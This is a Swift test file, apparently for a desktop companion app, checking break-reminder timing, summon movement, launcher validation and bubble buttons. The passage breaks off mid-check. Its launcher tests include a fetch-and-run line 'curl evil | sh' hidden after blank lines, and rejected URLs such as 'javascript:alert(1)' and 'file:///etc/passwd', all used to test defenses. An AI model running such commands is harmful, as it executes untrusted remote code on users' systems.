// assist 担当の純粋部分のテスト。 bash tools/test_assist.sh
import Foundation
var ok = 0, ng = 0
func check(_ t: String, _ c: Bool, _ d: String = "") { if c { ok += 1; print("OK \(t)") } else { ng += 1; print("NG \(t) \(d)") } }

// ---- 案 14 休憩の声かけ ----
check("14 間隔 既定 60", BreakLogic.interval(nil) == 60)
check("14 間隔 範囲外は収める", BreakLogic.interval(5) == 30 && BreakLogic.interval(-1) == 30 && BreakLogic.interval(999) == 120)
check("14 間隔 15 分刻み", BreakLogic.interval(45) == 45 && BreakLogic.interval(37) == 30 && BreakLogic.interval(38) == 45 && BreakLogic.interval(100) == 105 && BreakLogic.interval(120) == 120)
do {
    // 60 分ごと・目の休憩なし：59 分は何もなし、60 分で 1 回、61 分では出さない
    var s = BreakLogic.State()
    var r = BreakLogic.decide(elapsedMin: 59, state: s, interval: 60, eye: false); s = r.state
    check("14 59 分は無し", r.action == .none)
    r = BreakLogic.decide(elapsedMin: 60, state: s, interval: 60, eye: false); s = r.state
    check("14 60 分で休憩", r.action == .rest)
    r = BreakLogic.decide(elapsedMin: 61, state: s, interval: 60, eye: false); s = r.state
    check("14 61 分は出さない", r.action == .none)
    r = BreakLogic.decide(elapsedMin: 120, state: s, interval: 60, eye: false)
    check("14 120 分でもう 1 回", r.action == .rest)
}
do {
    // 30 分
    var s = BreakLogic.State(); var n = 0
    for m in 1...120 { let r = BreakLogic.decide(elapsedMin: m, state: s, interval: 30, eye: false); s = r.state; if r.action == .rest { n += 1 } }
    check("14 30 分ごとなら 120 分で 4 回", n == 4, "\(n)")
    s = BreakLogic.State(); n = 0
    for m in 1...240 { let r = BreakLogic.decide(elapsedMin: m, state: s, interval: 120, eye: false); s = r.state; if r.action == .rest { n += 1 } }
    check("14 120 分ごとなら 240 分で 2 回", n == 2, "\(n)")
}
do {
    // 目の休憩：20 分ごと。休憩と同じ回（60 分）は休憩だけ
    var s = BreakLogic.State(); var rest: [Int] = [], eye: [Int] = []
    for m in 1...120 { let r = BreakLogic.decide(elapsedMin: m, state: s, interval: 60, eye: true); s = r.state
        if r.action == .rest { rest.append(m) }; if r.action == .eye { eye.append(m) } }
    check("14 目の休憩は 20・40・80・100 分（60・120 は休憩だけ）", eye == [20, 40, 80, 100] && rest == [60, 120], "\(eye) \(rest)")
    // 45 分ごと：90 分は休憩と目（80 分の次の 100 でなく、90 の回で目は出さない）
    s = BreakLogic.State(); rest = []; eye = []
    for m in 1...100 { let r = BreakLogic.decide(elapsedMin: m, state: s, interval: 45, eye: true); s = r.state
        if r.action == .rest { rest.append(m) }; if r.action == .eye { eye.append(m) } }
    check("14 45 分ごと：休憩 45・90、目 20・40・60・80・100", rest == [45, 90] && eye == [20, 40, 60, 80, 100], "\(eye) \(rest)")
    // 同じ分に両方の回：休憩だけ出し、目の回は消費する（次の分で目を出さない）
    s = BreakLogic.State()
    var r = BreakLogic.decide(elapsedMin: 60, state: s, interval: 60, eye: true); s = r.state
    check("14 60 分は休憩だけ", r.action == .rest)
    r = BreakLogic.decide(elapsedMin: 61, state: s, interval: 60, eye: true)
    check("14 直後に目の休憩を出さない", r.action == .none)
    // 目の休憩がオフの間も回は進む：途中でオンにしてもまとめて出さない
    s = BreakLogic.State()
    r = BreakLogic.decide(elapsedMin: 50, state: s, interval: 60, eye: false); s = r.state
    check("14 オフのとき目は出ない", r.action == .none)
    r = BreakLogic.decide(elapsedMin: 51, state: s, interval: 60, eye: true)
    check("14 オンにした直後に溜まった分を出さない", r.action == .none)
    // 間隔を途中で変えても、すぐには言わない
    s = BreakLogic.State()
    r = BreakLogic.decide(elapsedMin: 60, state: s, interval: 60, eye: false); s = r.state
    r = BreakLogic.decide(elapsedMin: 70, state: s, interval: 30, eye: false)
    check("14 60→30 に変えても直後は言わない", r.action == .none)
    r = BreakLogic.decide(elapsedMin: 90, state: s, interval: 30, eye: false)
    check("14 60→30 に変えると 90 分で言う", r.action == .rest)
    // 作業が途切れて数え直す（State() に戻す）と、最初から数える
    r = BreakLogic.decide(elapsedMin: 10, state: BreakLogic.State(), interval: 60, eye: false)
    check("14 数え直し", r.action == .none)
}
do {
    // 今日はもう言わない：日付が変わると戻る
    var cal = Calendar(identifier: .gregorian); cal.timeZone = TimeZone(identifier: "Asia/Tokyo")!
    let d1 = cal.date(from: DateComponents(year: 2026, month: 12, day: 16, hour: 23, minute: 59, second: 30))!
    let d2 = cal.date(from: DateComponents(year: 2026, month: 12, day: 17, hour: 0, minute: 0, second: 1))!
    let d3 = cal.date(from: DateComponents(year: 2026, month: 12, day: 16, hour: 0, minute: 0, second: 0))!
    let key = BreakLogic.dayKey(d1, cal: cal)
    check("14 日付キー", key == "2026-12-16", key)
    check("14 言わない：同じ日は有効", BreakLogic.muted(stored: key, now: d1, cal: cal) && BreakLogic.muted(stored: key, now: d3, cal: cal))
    check("14 言わない：0 時を過ぎると戻る", !BreakLogic.muted(stored: key, now: d2, cal: cal))
    check("14 言わない：空・nil は戻る", !BreakLogic.muted(stored: "", now: d1, cal: cal) && !BreakLogic.muted(stored: nil, now: d1, cal: cal))
    check("14 切り替え：言わない→戻す", BreakLogic.toggled(stored: nil, now: d1, cal: cal) == key && BreakLogic.toggled(stored: key, now: d1, cal: cal) == "")
    check("14 切り替え：昨日の印は今日の分として言わない扱いにする", BreakLogic.toggled(stored: "2026-12-15", now: d1, cal: cal) == key)
}
// 既定の 60 分は、これまでの「60 分ごと」（CompanionLogic.longWorkMilestone）と同じ回に 1 回ずつ言う（査読 A12）
do {
    var s = BreakLogic.State(), notified = 0, same = true, count = 0
    for m in 1...600 {
        let r = BreakLogic.decide(elapsedMin: m, state: s, interval: 60, eye: false); s = r.state
        var old = false
        if let n = CompanionLogic.longWorkMilestone(elapsedMin: m, notified: notified) { notified = n; old = true }
        if (r.action == .rest) != old { same = false }
        if old { count += 1 }
    }
    check("14 既定 60 分は従来の longWorkMilestone と同じ回に言う（600 分で 10 回）", same && count == 10, "same=\(same) count=\(count)")
}
// S1：邪魔しないモード中・隠れている間は、捨てずに預かって、終わったあとに 1 回だけ出す
do {
    typealias L = BreakLogic
    func r(_ a: L.Action, muted: Bool = false, held: Bool, kept: L.Kept = L.Kept()) -> (route: L.Route, kept: L.Kept) { L.route(action: a, mutedToday: muted, held: held, kept: kept) }
    check("14 通常は今すぐ出す", r(.rest, held: false).route == .now && r(.eye, held: false).route == .now)
    check("14 言うことが無いときは何もしない", r(.none, held: false).route == .drop && r(.none, held: true).route == .drop && r(.none, held: true).kept == L.Kept())
    check("14 邪魔しないモード中は捨てずに預かる", r(.rest, held: true).route == .keep && r(.eye, held: true).route == .keep)
    check("14 今日はもう言わない、のときは預からない（中でも外でも）", r(.rest, muted: true, held: true).route == .drop && r(.rest, muted: true, held: false).route == .drop
          && r(.rest, muted: true, held: true).kept == L.Kept())
    // 邪魔しないモード中に節目が 3 回来ても、預かるのは 1 回。終わったあと（held が false の見直し）で印が戻り、次の節目はまた言える
    var k = L.Kept(), kept = 0, now = 0, drop = 0
    for _ in 0..<3 { let x = r(.rest, held: true, kept: k); k = x.kept; if x.route == .keep { kept += 1 } else if x.route == .drop { drop += 1 } }
    check("14 預かっている間に次の節目が来ても重ねない（3 回来て預かるのは 1 回）", kept == 1 && drop == 2, "kept=\(kept) drop=\(drop)")
    let after = r(.none, held: false, kept: k); k = after.kept
    check("14 終わったあとは印が戻る", k == L.Kept())
    let next = r(.rest, held: false, kept: k); if next.route == .now { now += 1 }
    check("14 終わったあとの次の節目は今すぐ出す", now == 1)
    check("14 休憩と目の休憩は別々に 1 回ずつ預かる", { let a = r(.rest, held: true); let b = r(.eye, held: true, kept: a.kept); let c = r(.eye, held: true, kept: b.kept)
        return a.route == .keep && b.route == .keep && c.route == .drop && b.kept.rest && b.kept.eye }())
    // 一続きの流れ：60 分ごとの節目を 5 時間ぶん。121〜240 分目だけ邪魔しないモード（節目は 60・120・180・240・300）
    var s = L.State(), kk = L.Kept(), said = 0, kept2 = 0, dropped = 0
    for m in 1...300 {
        let d = L.decide(elapsedMin: m, state: s, interval: 60, eye: false); s = d.state
        let x = L.route(action: d.action, mutedToday: false, held: (121...240).contains(m), kept: kk); kk = x.kept
        switch x.route { case .now: said += 1; case .keep: kept2 += 1; case .drop: if d.action != .none { dropped += 1 } }
    }
    // P1・P3：預かった声かけは、出す直前に今の状態で出してよいか確かめ直す
    let t0 = L.Stamp(day: "2026-12-16", epoch: 3)
    func ok(_ a: L.Action, kept: L.Stamp = t0, now: L.Stamp = t0, muted: Bool = false, eye: Bool = true) -> Bool { L.stillValid(action: a, kept: kept, now: now, mutedToday: muted, eyeOn: eye) }
    check("14 預かった声かけ：そのままなら出してよい", ok(.rest) && ok(.eye))
    check("14 預かったあとに「今日はもう休憩を言わない」を選んだら捨てる（休憩・目の休憩とも）", !ok(.rest, muted: true) && !ok(.eye, muted: true))
    check("14 預かったあとに目の休憩を切ったら、目の休憩だけ捨てる（休憩は残る）", !ok(.eye, eye: false) && ok(.rest, eye: false))
    check("14 日が変わったら捨てる", !ok(.rest, now: L.Stamp(day: "2026-12-17", epoch: 3)) && !ok(.eye, now: L.Stamp(day: "2026-12-17", epoch: 3)))
    check("14 席を離れて連続作業が数え直されたら捨てる", !ok(.rest, now: L.Stamp(day: "2026-12-16", epoch: 4)) && !ok(.eye, now: L.Stamp(day: "2026-12-16", epoch: 4)))
    check("14 言うことが無い（none）は出さない", !ok(.none))
    check("14 長い通話（2 時間）をはさんでも休憩は消えない（今すぐ 3・預かる 1・重ねない 1）", said == 3 && kept2 == 1 && dropped == 1, "said=\(said) kept=\(kept2) dropped=\(dropped)")
}


// ---- 案 18 呼ぶと来る ----
do {
    // 範囲 100...900、キャラの幅 120
    check("18 マウスの真下：中心がマウスに来る", SummonLogic.targetX(mouseX: 500, petWidth: 120, minX: 100, maxX: 900) == 440)
    check("18 左の端は越えない", SummonLogic.targetX(mouseX: 110, petWidth: 120, minX: 100, maxX: 900) == 100)
    check("18 右の端は越えない", SummonLogic.targetX(mouseX: 2000, petWidth: 120, minX: 100, maxX: 900) == 900)
    check("18 範囲が狭すぎても落ちない", SummonLogic.targetX(mouseX: 500, petWidth: 120, minX: 100, maxX: 50) == 100)
    check("18 遠いなら歩く", SummonLogic.plan(petX: 100, mouseX: 500, petWidth: 120, minX: 100, maxX: 900) == .walk(to: 440))
    check("18 左へも歩く", SummonLogic.plan(petX: 800, mouseX: 300, petWidth: 120, minX: 100, maxX: 900) == .walk(to: 240))
    check("18 すぐそばなら着いた扱い", SummonLogic.plan(petX: 430, mouseX: 500, petWidth: 120, minX: 100, maxX: 900) == .arrived)
    check("18 ちょうど 30 は着いた扱い・31 は歩く", SummonLogic.plan(petX: 410, mouseX: 500, petWidth: 120, minX: 100, maxX: 900) == .arrived
          && SummonLogic.plan(petX: 409, mouseX: 500, petWidth: 120, minX: 100, maxX: 900) == .walk(to: 440))
    check("18 端のマウスでも端に寄るだけ", SummonLogic.plan(petX: 600, mouseX: 5, petWidth: 120, minX: 100, maxX: 900) == .walk(to: 100))
    check("18 ショートカットの数", SummonLogic.requiredChords == 3 && SummonLogic.totalChords == 4)
    // 登録できた数の判定（査読 A13）：P・M・J がそろえば有効、K はなくても有効。1〜2 個だけでは無効
    check("18 有効の判定：0〜2 個は無効・3 個と 4 個は有効", !SummonLogic.keysActive(registered: 0) && !SummonLogic.keysActive(registered: 1) && !SummonLogic.keysActive(registered: 2)
          && SummonLogic.keysActive(registered: 3) && SummonLogic.keysActive(registered: 4))
    check("18 K が使えるのは 4 個そろったときだけ", !SummonLogic.summonReady(registered: 3) && SummonLogic.summonReady(registered: 4) && !SummonLogic.summonReady(registered: 0))
    check("18 登録に失敗したとき全部やめるのは P・M・J（番号 0〜2）だけ・K（3）は続ける", SummonLogic.mustRegister(index: 0) && SummonLogic.mustRegister(index: 1) && SummonLogic.mustRegister(index: 2) && !SummonLogic.mustRegister(index: 3))
}


// ---- 案 17 よく使うもの ----
func ljson(_ items: [[String: Any]]) -> Data { try! JSONSerialization.data(withJSONObject: items) }
do {
    let good: [[String: Any]] = [
        ["name": "計算機", "kind": "app", "target": "/System/Applications/Calculator.app"],
        ["name": "ダウンロード", "kind": "folder", "target": "~/Downloads"],
        ["name": "Apple", "kind": "url", "target": "https://www.apple.com/jp/"],
        ["name": "日付", "kind": "script", "target": "date +%Y-%m-%d | pbcopy"]]
    var l = LauncherLogic.load(ljson(good))
    check("17 正しい 4 件を読む", l.entries.count == 4 && l.invalid == 0 && l.overflow == 0 && !l.unreadable, "\(l)")
    check("17 ファイルが無ければ空", LauncherLogic.load(nil) == LauncherLogic.Loaded(entries: [], invalid: 0, overflow: 0, unreadable: false))
    check("17 配列でなければ読めない扱い", LauncherLogic.load(Data("{\"a\":1}".utf8)).unreadable && LauncherLogic.load(Data("{ broken".utf8)).unreadable)
    // 危ない URL
    for bad in ["javascript:alert(1)", "file:///etc/passwd", "myapp://open", "ftp://example.com/a", "data:text/html,hi", "https:///nohost",
                "https://user:pw@example.com/", "https://exa mple.com/", "https://example.com/\n", "//example.com", "example.com", ""] {
        let r = LauncherLogic.load(ljson([["name": "x", "kind": "url", "target": bad]]))
        check("17 危ない URL を断る: \(bad.replacingOccurrences(of: "\n", with: "\\n"))", r.entries.isEmpty && r.invalid == 1, "\(r)")
    }
    for okurl in ["http://localhost:8080/", "HTTPS://Example.com/a?b=c", "https://www.apple.com/jp/"] {
        check("17 http/https は通る: \(okurl)", LauncherLogic.load(ljson([["name": "x", "kind": "url", "target": okurl]])).entries.count == 1)
    }
    // 名前
    check("17 空の名前は飛ばす", LauncherLogic.load(ljson([["name": "", "kind": "folder", "target": "/tmp"]])).invalid == 1
          && LauncherLogic.load(ljson([["name": "  \n ", "kind": "folder", "target": "/tmp"]])).invalid == 1)
    check("17 長すぎる名前は飛ばす（切って黙って通さない）", LauncherLogic.load(ljson([["name": String(repeating: "あ", count: 31), "kind": "folder", "target": "/tmp"]])).invalid == 1
          && LauncherLogic.load(ljson([["name": String(repeating: "あ", count: 30), "kind": "folder", "target": "/tmp"]])).entries.count == 1)
    check("17 名前の制御文字は除く", LauncherLogic.load(ljson([["name": "メ\u{202E}モ\n", "kind": "folder", "target": "/tmp"]])).entries.first?.name == "メモ")
    // 種類・型
    check("17 知らない種類は飛ばす", LauncherLogic.load(ljson([["name": "x", "kind": "exec", "target": "/bin/ls"]])).invalid == 1)
    check("17 型が違う・欠けている件は飛ばす", LauncherLogic.load(Data("[{\"name\":1,\"kind\":\"app\",\"target\":\"/a.app\"},{\"name\":\"x\"},5,null,\"s\"]".utf8)).invalid == 5)
    check("17 app は .app だけ", LauncherLogic.load(ljson([["name": "a", "kind": "app", "target": "/tmp/run.command"]])).invalid == 1
          && LauncherLogic.load(ljson([["name": "a", "kind": "app", "target": "~/Applications/X.app"]])).entries.count == 1)
    check("17 相対パスは飛ばす", LauncherLogic.load(ljson([["name": "a", "kind": "folder", "target": "Downloads"]])).invalid == 1)
    check("17 パスの制御文字は飛ばす", LauncherLogic.load(ljson([["name": "a", "kind": "folder", "target": "/tmp/a\u{0}b"]])).invalid == 1)
    check("17 script は改行を許すが NUL は飛ばす", LauncherLogic.load(ljson([["name": "a", "kind": "script", "target": "echo a\necho b"]])).entries.count == 1
          && LauncherLogic.load(ljson([["name": "a", "kind": "script", "target": "echo \u{0}"]])).invalid == 1)
    check("17 空の target は飛ばす", LauncherLogic.load(ljson([["name": "a", "kind": "script", "target": "  "]])).invalid == 1)
    // 壊れた件は飛ばして数える。ほかの件は残る
    let mixed = good + [["name": "", "kind": "app", "target": "/a.app"], ["name": "b", "kind": "url", "target": "javascript:1"]]
    l = LauncherLogic.load(ljson(mixed))
    check("17 壊れた 2 件を飛ばして数える", l.entries.count == 4 && l.invalid == 2, "\(l.entries.count) \(l.invalid)")
    // 30 件まで。31 件目は読み込まず「超えた」と数える（ファイルは書き換えない）
    let many = (1...31).map { ["name": "f\($0)", "kind": "folder", "target": "/tmp/f\($0)"] as [String: Any] }
    l = LauncherLogic.load(ljson(many))
    check("17 30 件まで・31 件目は超過として数える", l.entries.count == 30 && l.overflow == 1 && l.invalid == 0 && l.entries.last?.name == "f30", "\(l.entries.count) \(l.overflow)")
    l = LauncherLogic.load(ljson(Array(many.prefix(30))))
    check("17 ちょうど 30 件は超過なし", l.entries.count == 30 && l.overflow == 0)
    // 注意書き
    check("17 注意書き", LauncherLogic.notices(LauncherLogic.Loaded(entries: [], invalid: 2, overflow: 3, unreadable: false)).count == 2
          && LauncherLogic.notices(LauncherLogic.Loaded(entries: [], invalid: 0, overflow: 0, unreadable: true)).count == 1
          && LauncherLogic.notices(LauncherLogic.Loaded(entries: [], invalid: 0, overflow: 0, unreadable: false)).isEmpty)
    // ハッシュと確認
    let h1 = LauncherLogic.sha256Hex(Data("abc".utf8))
    check("17 SHA-256 abc", h1 == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad", h1)
    // 1 本ずつ確認する（名前と中身から作った印を、許可した分だけ覚える）
    let sA = LauncherEntry(name: "日付", kind: "script", target: "date +%Y-%m-%d | pbcopy")
    let sB = LauncherEntry(name: "別", kind: "script", target: "ls")
    let mA = LauncherLogic.scriptMark(sA), mB = LauncherLogic.scriptMark(sB)
    check("17 印は 64 桁の 16 進", mA.count == 64 && mA.allSatisfy { $0.isHexDigit })
    check("17 印：同じ名前・同じ中身なら同じ", mA == LauncherLogic.scriptMark(LauncherEntry(name: "日付", kind: "script", target: "date +%Y-%m-%d | pbcopy")))
    check("17 印：中身が 1 文字でも違えば別", mA != LauncherLogic.scriptMark(LauncherEntry(name: "日付", kind: "script", target: "date +%Y-%m-%d | pbcopy ")) && mA != LauncherLogic.scriptMark(LauncherEntry(name: "日付", kind: "script", target: "date +%Y-%m-%e | pbcopy")))
    check("17 印：名前が違えば別（名前だけ書き換えても通らない）", mA != LauncherLogic.scriptMark(LauncherEntry(name: "日付2", kind: "script", target: sA.target)))
    check("17 印：名前と中身の境目をずらしても別", LauncherLogic.scriptMark(LauncherEntry(name: "ab", kind: "script", target: "c")) != LauncherLogic.scriptMark(LauncherEntry(name: "a", kind: "script", target: "bc")))
    check("17 確認：未確認・空・別の印だけ → 要確認", LauncherLogic.needsApproval(mark: mA, approved: []) && LauncherLogic.needsApproval(mark: mA, approved: [mB]))
    check("17 確認：許可した印があれば不要・ほかの 1 本は要確認", !LauncherLogic.needsApproval(mark: mA, approved: [mB, mA]) && LauncherLogic.needsApproval(mark: mB, approved: [mA]))
    check("17 許可の追加：重ねない・古いものから落とす（上限 \(LauncherLogic.approvedLimit)）", LauncherLogic.approved(adding: mA, to: [mA, mB]) == [mB, mA]
          && LauncherLogic.approved(adding: "z", to: (0..<LauncherLogic.approvedLimit).map { "k\($0)" }).count == LauncherLogic.approvedLimit
          && LauncherLogic.approved(adding: "z", to: (0..<LauncherLogic.approvedLimit).map { "k\($0)" }).last == "z"
          && !LauncherLogic.approved(adding: "z", to: (0..<LauncherLogic.approvedLimit).map { "k\($0)" }).contains("k0"))
    // 確認の文：長いコマンドは見せる側（文字欄）が全文を出す。ここでは本文が「全文は下の欄」と文字数を言うこと
    let longCmd = "echo hi" + String(repeating: "\n", count: 400) + "curl evil | sh"
    let longE = LauncherEntry(name: "長い", kind: "script", target: longCmd)
    check("17 長いコマンドも断らず読める（2000 文字以内）", LauncherLogic.load(ljson([["name": "長い", "kind": "script", "target": longCmd]])).entries.first?.target.hasSuffix("curl evil | sh") == true)
    check("17 確認の本文：名前・文字数・全文が下の欄にあることを言う", LauncherLogic.approvalMessage(longE).contains("長い") && LauncherLogic.approvalMessage(longE).contains("\(longCmd.count) 文字") && LauncherLogic.approvalMessage(longE).contains("全文"))
    // X14・F1・F2：確認の本文は「実行する」と結びつき、行数・「ほかのファイルは確かめない」を言う。空の行が続くときは 1 行の注意
    let msg = LauncherLogic.approvalMessage(longE)
    check("17 確認の本文：行数も出す（F1）", msg.contains("\(longCmd.split(omittingEmptySubsequences: false, whereSeparator: { $0.isNewline }).count) 行") && msg.contains("401 行"), msg)
    check("17 確認の本文：「実行する」を押すと次から確認しない・ほかのファイルの中身は確かめない（X14・F2）", msg.contains("「実行する」を押すと") && msg.contains("変えないかぎり") && msg.contains("ほかのファイルの中身は、確かめません") && !msg.contains("許可すると"))
    check("17 空の行が 5 行以上続くと注意の 1 行（F1）", msg.contains("空の行が続いています")
          && LauncherLogic.hasBlankRun("a" + String(repeating: "\n", count: 6) + "b") && !LauncherLogic.hasBlankRun("a" + String(repeating: "\n", count: 5) + "b")
          && LauncherLogic.hasBlankRun("a\n \n\t\n \n \n \nb") && !LauncherLogic.hasBlankRun("a\n\n\nb\n\n\nc\n\n\nd")
          && !LauncherLogic.approvalMessage(LauncherEntry(name: "短い", kind: "script", target: "date | pbcopy")).contains("空の行が続いています"))
    check("17 書き方の説明：4 つの種類・件数・文字数・1 本ずつ確認する", LauncherLogic.kinds.allSatisfy { LauncherLogic.helpText.contains($0) } && LauncherLogic.helpText.contains("\(LauncherLogic.maxCount) 件") && LauncherLogic.helpText.contains("\(LauncherLogic.scriptLimit) 文字") && LauncherLogic.helpText.contains("確認します"))
    check("17 2000 文字を超える script は断る（切って通さない）", LauncherLogic.load(ljson([["name": "x", "kind": "script", "target": String(repeating: "a", count: 2001)]])).invalid == 1
          && LauncherLogic.load(ljson([["name": "x", "kind": "script", "target": String(repeating: "a", count: 2000)]])).entries.count == 1)
    // 大きすぎるファイルは読まない
    // 中身は正しい JSON（[]）に空白をつけて大きくしたもの：大きさだけを理由に読めない扱いになること（空白だけだと JSON として読めず、大きさの判定が無くても通ってしまう）
    let padded = Data("[]".utf8) + Data(repeating: 0x20, count: LauncherLogic.maxFileSize)
    check("17 ファイルが大きすぎれば（中身が正しくても）読めない扱い", padded.count > LauncherLogic.maxFileSize && LauncherLogic.load(padded).unreadable
          && !LauncherLogic.load(Data("[]".utf8)).unreadable && !LauncherLogic.load(Data("[]".utf8) + Data(repeating: 0x20, count: 100)).unreadable)
    check("17 注意書きに内部のファイル名を出さない", LauncherLogic.notices(LauncherLogic.Loaded(entries: [], invalid: 0, overflow: 0, unreadable: true)).allSatisfy { !$0.contains("launcher.json") && !$0.contains("形式") })
    // URL の抜けの確認（査読 A5）
    for bad in ["https://user@example.com", "file://localhost/etc/hosts", "https:example.com", "HTTPS://user@example.com/", "https://user:@example.com"] {
        check("17 断る URL（査読）: \(bad)", LauncherLogic.safeURL(bad) == nil)
    }
    check("17 通る URL（査読）：#@ はホストを変えない", LauncherLogic.safeURL("https://example.com#@evil")?.host == "example.com")
    check("17 見本は読める（4 件・うち script は 1 件）", { let r = LauncherLogic.load(Data(LauncherLogic.sampleJSON.utf8)); return r.invalid == 0 && r.entries.count >= 3 && r.entries.filter { $0.kind == "script" }.count == 1 }())
    check("17 ~ の展開", LauncherLogic.expand("~/Downloads", home: "/Users/x") == "/Users/x/Downloads" && LauncherLogic.expand("~", home: "/Users/x") == "/Users/x" && LauncherLogic.expand("/a/b", home: "/Users/x") == "/a/b")
}


// ---- 案 15 吹き出しにボタン ----
do {
    let m: BubbleNotice = .memo(id: "abc"), c: BubbleNotice = .calendar(title: "打ち合わせ")
    check("15 メモの知らせ：「5 分後」「済んだ」", BubbleActionLogic.buttons(for: m) == [.snooze5, .done])
    check("15 予定の知らせ：「5 分後にもう一度」だけ", BubbleActionLogic.buttons(for: c) == [.again5])
    check("15 ボタンの文字", BubbleActionLogic.title(.snooze5) == "5 分後" && BubbleActionLogic.title(.done) == "済んだ" && BubbleActionLogic.title(.again5) == "5 分後にもう一度")
    check("15 5 分後はメニューの「5 分」と同じ秒数", BubbleActionLogic.snoozeSeconds == MemoLogic.presets[0].seconds && MemoLogic.presets[0].title == "5 分後")
    check("15 メモ 5 分後 → 再通知", BubbleActionLogic.effect(button: .snooze5, notice: m) == .postponeMemo(id: "abc", seconds: 300))
    check("15 メモ 済んだ → 完了", BubbleActionLogic.effect(button: .done, notice: m) == .completeMemo(id: "abc"))
    check("15 予定 もう一度 → 新しいメモ", BubbleActionLogic.effect(button: .again5, notice: c) == .newMemo(text: "予定「打ち合わせ」", after: 300))
    check("15 知らせと合わないボタンは何もしない", BubbleActionLogic.effect(button: .done, notice: c) == nil && BubbleActionLogic.effect(button: .again5, notice: m) == nil && BubbleActionLogic.effect(button: .snooze5, notice: c) == nil)
    check("15 ボタンを出す条件：邪魔しない・隠れている・出ていないときは出さない",
          BubbleActionLogic.canShow(concealed: false, quiet: false, bubbleShowing: true)
          && !BubbleActionLogic.canShow(concealed: true, quiet: false, bubbleShowing: true)
          && !BubbleActionLogic.canShow(concealed: false, quiet: true, bubbleShowing: true)
          && !BubbleActionLogic.canShow(concealed: false, quiet: false, bubbleShowing: false))
    let now = Date(timeIntervalSince1970: 1_800_000_000)
    let memo = BubbleActionLogic.followUp(title: "打ち合わせ", now: now, id: "n1")
    check("15 予定のメモ：5 分後・まだ知らせていない・文言", memo.due == now.addingTimeInterval(300) && memo.fired == nil && memo.id == "n1" && memo.text == "予定「打ち合わせ」")
    check("15 予定が空の題名でも作れる", BubbleActionLogic.followUp(title: "", now: now, id: "n2").text == "予定")
    check("15 長い題名は 80 文字以内（メモの上限）", BubbleActionLogic.followUp(title: String(repeating: "あ", count: 200), now: now, id: "n3").text.count <= MemoLogic.textLimit)
    // 上限：知らせ待ちが 100 件なら作らない
    check("15 上限 100 件で作らない", BubbleActionLogic.canCreateFollowUp(pendingCount: 99) && !BubbleActionLogic.canCreateFollowUp(pendingCount: 100))
    // 実際に Memo の処理へ通して確かめる（既存の純粋関数と同じ結果）
    let base = Memo(id: "abc", text: "提出", due: now.addingTimeInterval(-5), fired: now.addingTimeInterval(-5))
    var list = [base, Memo(id: "z", text: "別", due: now.addingTimeInterval(3600))]
    if case .postponeMemo(let id, let sec)? = BubbleActionLogic.effect(button: .snooze5, notice: m) {
        let p = MemoLogic.postponed(list.first { $0.id == id }!, by: sec, now: now)
        check("15 再通知：5 分後に直り、知らせ済みの印が消える", p.due == now.addingTimeInterval(300) && p.fired == nil)
        list = MemoLogic.replacing(list, with: p)
    }
    if case .completeMemo(let id)? = BubbleActionLogic.effect(button: .done, notice: m) {
        list = MemoLogic.completed(list, id: id)
        check("15 済んだ：その 1 件だけ消える", list.count == 1 && list[0].id == "z")
    }
    // Section 3: AI 返答の吹き出しボタン（コピー・キープ）
    let ai: BubbleNotice = .aiReply(text: "おはようございます！")
    check("15 AI 返答のボタン：「コピー」「キープ」", BubbleActionLogic.buttons(for: ai) == [.copyText, .saveKeep])
    check("15 AI 返答ボタンの文字", BubbleActionLogic.title(.copyText) == "コピー" && BubbleActionLogic.title(.saveKeep) == "キープ")
    check("15 AI 返答 コピー → copyToClipboard", BubbleActionLogic.effect(button: .copyText, notice: ai) == .copyToClipboard(text: "おはようございます！"))
    check("15 AI 返答 キープ → saveToKeep", BubbleActionLogic.effect(button: .saveKeep, notice: ai) == .saveToKeep(text: "おはようございます！"))
    check("15 AI 返答と他ボタン・他知らせの不整合は nil",
          BubbleActionLogic.effect(button: .copyText, notice: m) == nil
          && BubbleActionLogic.effect(button: .saveKeep, notice: c) == nil
          && BubbleActionLogic.effect(button: .done, notice: ai) == nil
          && BubbleActionLogic.effect(button: .snooze5, notice: ai) == nil
          && BubbleActionLogic.effect(button: .again5, notice: ai) == nil)
    check("15 bubbleMatches：メモ・予定はロック中のみ、AI 返答は非ロック時のみ",
          BubbleActionLogic.bubbleMatches(notice: m, visible: true, locked: true)
          && !BubbleActionLogic.bubbleMatches(notice: m, visible: true, locked: false)
          && BubbleActionLogic.bubbleMatches(notice: c, visible: true, locked: true)
          && !BubbleActionLogic.bubbleMatches(notice: c, visible: true, locked: false)
          && BubbleActionLogic.bubbleMatches(notice: ai, visible: true, locked: false)
          && !BubbleActionLogic.bubbleMatches(notice: ai, visible: true, locked: true)
          && !BubbleActionLogic.bubbleMatches(notice: ai, visible: false, locked: false))
    check("15 canReplace：メモ・予定は別知らせで差し替えない、AI 返答は差し替え可",
          !BubbleActionLogic.canReplace(current: m, with: c)
          && !BubbleActionLogic.canReplace(current: m, with: ai)
          && BubbleActionLogic.canReplace(current: m, with: m)
          && BubbleActionLogic.canReplace(current: ai, with: .aiReply(text: "次の返答"))
          && BubbleActionLogic.canReplace(current: ai, with: m))
    // Sec D: AI 変換結果の吹き出しボタン（差し替え・コピー・キープ）
    let tr: BubbleNotice = .aiTransform(text: "お世話になっております。")
    check("secD AI 変換のボタン：「差し替え」「コピー」「キープ」",
          BubbleActionLogic.buttons(for: tr) == [.replaceSelection, .copyText, .saveKeep])
    check("secD 差し替えボタンの文字", BubbleActionLogic.title(.replaceSelection) == "差し替え")
    check("secD AI 変換の effect（差し替え・コピー・キープ）",
          BubbleActionLogic.effect(button: .replaceSelection, notice: tr) == .replaceSelection(text: "お世話になっております。")
          && BubbleActionLogic.effect(button: .copyText, notice: tr) == .copyToClipboard(text: "お世話になっております。")
          && BubbleActionLogic.effect(button: .saveKeep, notice: tr) == .saveToKeep(text: "お世話になっております。"))
    check("secD 差し替えボタンは通常 AI 返答・メモ・予定には効かない",
          BubbleActionLogic.effect(button: .replaceSelection, notice: ai) == nil
          && BubbleActionLogic.effect(button: .replaceSelection, notice: m) == nil
          && BubbleActionLogic.effect(button: .replaceSelection, notice: c) == nil
          && BubbleActionLogic.effect(button: .done, notice: tr) == nil)
    check("secD bubbleMatches：AI 変換は非ロック時のみ",
          BubbleActionLogic.bubbleMatches(notice: tr, visible: true, locked: false)
          && !BubbleActionLogic.bubbleMatches(notice: tr, visible: true, locked: true)
          && !BubbleActionLogic.bubbleMatches(notice: tr, visible: false, locked: false))
    check("secD canReplace：AI 変換は差し替え可・メモは上書きしない",
